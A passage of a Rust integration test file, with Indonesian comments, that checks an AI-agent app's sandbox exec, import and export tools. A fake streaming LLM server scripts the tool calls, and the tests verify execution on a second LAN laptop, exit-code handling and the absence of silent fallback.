    let st = wait_done(|| async move { app_ref.api("GET", "/api/box", None).await.1 }).await;
    let log = st["install"]["log"].as_array().unwrap().iter().filter_map(Value::as_str).collect::<Vec<_>>().join("\n");
    assert!(!log.contains("Membersihkan"), "{log}");
    assert!(log.contains("sudah ada"), "{log}");
    assert_eq!(app.api("POST", "/api/box/remove", Some(json!({}))).await.0, 200);
}

// ------------------------------------------------------------------------------------------------ agen -> offload

struct Fake {
    replies: Mutex<VecDeque<(&'static str, Value)>>,
}

async fn completions(State(f): State<Arc<Fake>>, axum::Json(_b): axum::Json<Value>) -> impl IntoResponse {
    let r = f.replies.lock().unwrap().pop_front();
    let chunks = match r {
        Some((name, args)) => vec![
            json!({ "choices": [{ "index": 0, "delta": { "tool_calls": [{ "index": 0, "id": "call_1", "type": "function", "function": { "name": name, "arguments": args.to_string() } }] }, "finish_reason": null }] }),
            json!({ "choices": [{ "index": 0, "delta": {}, "finish_reason": "tool_calls" }] }),
        ],
        None => vec![
            json!({ "choices": [{ "index": 0, "delta": { "content": "selesai" }, "finish_reason": null }] }),
            json!({ "choices": [{ "index": 0, "delta": {}, "finish_reason": "stop" }], "usage": { "prompt_tokens": 5, "completion_tokens": 3 } }),
        ],
    };
    let mut sse = String::new();
    for c in chunks {
        sse.push_str(&format!("data: {c}\n\n"));
    }
    sse.push_str("data: [DONE]\n\n");
    ([("content-type", "text/event-stream")], sse)
}

async fn start_llm(replies: Vec<(&'static str, Value)>) -> String {
    let f = Arc::new(Fake { replies: Mutex::new(replies.into()) });
    let app = Router::new().route("/chat/completions", post(completions)).with_state(f);
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}", l.local_addr().unwrap());
    tokio::spawn(async move {
        let _ = axum::serve(l, app).await;
    });
    url
}

/// Satu giliran chat sampai selesai; kembalikan semua pemanggilan tool.
async fn run_chat(app: &Proc, text: &str) -> Vec<Value> {
    let (_, chat) = app.api("POST", "/api/chats", Some(json!({ "modelId": "fake" }))).await;
    let id = chat["id"].as_str().unwrap().to_string();
    let (st, r) = app.api("POST", &format!("/api/chats/{id}/run"), Some(json!({ "text": text, "modelId": "fake", "mode": "chat" }))).await;
    assert_eq!(st, 202, "{r}");
    let mut resp = app.client.get(format!("{}/api/chats/{id}/events", app.base)).header("Cookie", format!("neva_token={}", app.token)).send().await.unwrap();
    let mut buf = String::new();
    let t0 = Instant::now();
    'outer: loop {
        assert!(t0.elapsed() < Duration::from_secs(60), "giliran chat tidak selesai");
        let chunk = tokio::time::timeout(Duration::from_secs(60), resp.chunk()).await.expect("aliran macet").unwrap();
        let Some(chunk) = chunk else { break };
        buf.push_str(&String::from_utf8_lossy(&chunk));
        while let Some(i) = buf.find("\n\n") {
            let block: String = buf.drain(..i + 2).collect();
            for line in block.lines() {
                if let Some(d) = line.strip_prefix("data:") {
                    if let Ok(ev) = serde_json::from_str::<Value>(d.trim()) {
                        if ev["type"] == "approval" {
                            app.api("POST", &format!("/api/chats/{id}/approve"), Some(json!({ "id": ev["id"], "decision": "allow" }))).await;
                        }
                        if ev["type"] == "done" {
                            break 'outer;
                        }
                    }
                }
            }
        }
    }
    let (_, c) = app.api("GET", &format!("/api/chats/{id}"), None).await;
    c["messages"].as_array().unwrap().iter().flat_map(|m| m["toolCalls"].as_array().cloned().unwrap_or_default()).collect()
}

#[tokio::test]
async fn agen_mengirim_tool_box_ke_laptop2_dan_tidak_mengulang_saat_putus() {
    if !can_work() {
        return;
    }
    let _g = SERIAL.lock().await;
    let mut h = start("ha", &[]);
    h.share().await;
    let (c, _) = h.lan_json("/lan/box/install", json!({ "rootfs": rootfs(&h.home), "limitRam": false })).await;
    assert_eq!(c, 200);
    let h_ref = &h;
    let st = wait_done(|| async move { h_ref.lan_json("/lan/box/install-state", json!({})).await.1 }).await;
    assert!(st["error"].is_null(), "{st}");

    let tag = rand_id();
    let imp = tmp("agen-src").join("proyek-agen");
    fs::create_dir_all(imp.join("sub")).unwrap();
    fs::write(imp.join("a.txt"), "isi a dari laptop utama").unwrap();
    fs::write(imp.join("sub/b.txt"), "isi b").unwrap();
    let (marker, dest, exp) = (format!("/work/lb-agen-{tag}.txt"), format!("/work/lb-agen-imp-{tag}"), format!("hasil-agen-{tag}"));
    let llm = start_llm(vec![
        ("box_exec", json!({ "command": format!("echo dari-laptop2 > {marker}; cat {marker}; exit 0") })),
        ("box_exec", json!({ "command": "echo gagal; exit 4" })),
        ("box_import", json!({ "host_path": s(&imp), "box_dir": dest })),
        ("box_exec", json!({ "command": format!("cat {dest}/a.txt; echo ' +dibaca-di-box' >> {dest}/a.txt") })),
        ("box_export", json!({ "box_path": dest, "name": exp })),
        ("box_import", json!({ "host_path": "/tidak/ada/di/laptop/utama", "box_dir": dest })),
    ])
    .await;
    let main = start("ma", &[]);
    let dir = main.home.join("models");
    fs::create_dir_all(&dir).unwrap();
    fs::write(dir.join("registry.json"), json!({ "models": [{ "id": "fake", "name": "Fake", "source": "openai", "baseUrl": llm, "apiName": "fake-model", "ctx": 128000, "ctxSet": true, "createdAt": 1 }] }).to_string()).unwrap();
    assert_eq!(main.api("PUT", "/api/settings", Some(json!({ "permissionMode": "penuh" }))).await.0, 200);
    let (c, r) = main.api("POST", "/api/lan/helper", Some(json!({ "code": h.code() }))).await;
    assert_eq!(c, 200, "{r}");
    assert_eq!(main.api("PUT", "/api/settings", Some(json!({ "lan": { "box": true } }))).await.0, 200);
    tokio::time::sleep(Duration::from_millis(5500)).await; // cache kemampuan laptop 2

    let calls = run_chat(&main, "uji box di laptop 2").await;
    assert_eq!(calls.len(), 6, "{calls:?}");
    let text = |i: usize| calls[i]["result"]["text"].as_str().unwrap_or("").to_string();
    // 1. box_exec berjalan di laptop 2 (laptop utama tidak punya ruang kerja sama sekali)
    assert!(!main.state.join("neva-box").exists());
    assert_eq!(calls[0]["status"], "done", "{calls:?}");
    assert!(text(0).contains("dari-laptop2") && text(0).contains("kode keluar 0"), "{}", text(0));
    assert_eq!(fs::read_to_string(&marker).unwrap().trim(), "dari-laptop2");
    // 2. kode keluar bukan 0 = galat tool, bukan galat jaringan
    assert_eq!(calls[1]["status"], "error");
    assert!(text(1).contains("gagal") && text(1).contains("kode keluar 4"), "{}", text(1));
    // 3. box_import: jalur host di LAPTOP UTAMA, isi masuk ke box laptop 2
    assert_eq!(calls[2]["status"], "done", "{calls:?}");
    assert!(text(2).contains("2 berkas") && text(2).contains("laptop 2"), "{}", text(2));
    assert_eq!(fs::read_to_string(format!("{dest}/sub/b.txt")).unwrap(), "isi b");
    assert!(text(3).contains("isi a dari laptop utama"), "{}", text(3));
    // 4. box_export: hasil ditulis ke folder kerja di LAPTOP UTAMA
    assert_eq!(calls[4]["status"], "done", "{calls:?}");
    let ws = main.home.join("workspace").join("hasil-box").join(&exp);
    let (_, st) = main.api("GET", "/api/box", None).await;
    assert!(text(4).contains(&s(&ws)) || ws.exists(), "{} / {st}", text(4));
    assert_eq!(fs::read_to_string(ws.join("a.txt")).unwrap(), "isi a dari laptop utama\n +dibaca-di-box\n".replace("\n +", " +").replace("laptop utama\n", "laptop utama").trim_end().to_string() + "\n", "isi hasil ekspor");
    // 5. jalur host yang tidak ada di laptop utama: galat jelas (bukan dicoba di laptop 2)
    assert_eq!(calls[5]["status"], "error");
    assert!(text(5).contains("Tidak ditemukan"), "{}", text(5));
    // folder sementara di laptop 2 bersih
    let work = h.home.join("lan-work").join("box");
    assert_eq!(fs::read_dir(&work).map(|d| d.count()).unwrap_or(0), 0);
    let _ = fs::remove_dir_all(&dest);
    let _ = fs::remove_file(&marker);
}

#[tokio::test]
async fn agen_tanpa_laptop2_tidak_jatuh_diam_diam_ke_ruang_kerja_lain() {
    if !can_work() {
        return;
    }
    let _g = SERIAL.lock().await;
    let llm = start_llm(vec![("box_exec", json!({ "command": "echo tidak-boleh-jalan > /work/lb-tanpa-laptop2.txt" }))]).await;
    let main = start("mb", &[]);
    let dir = main.home.join("models");
    fs::create_dir_all(&dir).unwrap();
    fs::write(dir.join("registry.json"), json!({ "models": [{ "id": "fake", "name": "Fake", "source": "openai", "baseUrl": llm, "apiName": "fake-model", "ctx": 128000, "ctxSet": true, "createdAt": 1 }] }).to_string()).unwrap();
    assert_eq!(main.api("PUT", "/api/settings", Some(json!({ "permissionMode": "penuh", "lan": { "box": true } }))).await.0, 200);
    let calls = run_chat(&main, "uji").await;
    assert_eq!(calls.len(), 1, "{calls:?}");
    assert_eq!(calls[0]["status"], "error");
    assert!(calls[0]["result"]["text"].as_str().unwrap().contains("Ruang kerja belum tersedia"), "{calls:?}");
    assert!(!Path::new("/work/lb-tanpa-laptop2.txt").exists());
}
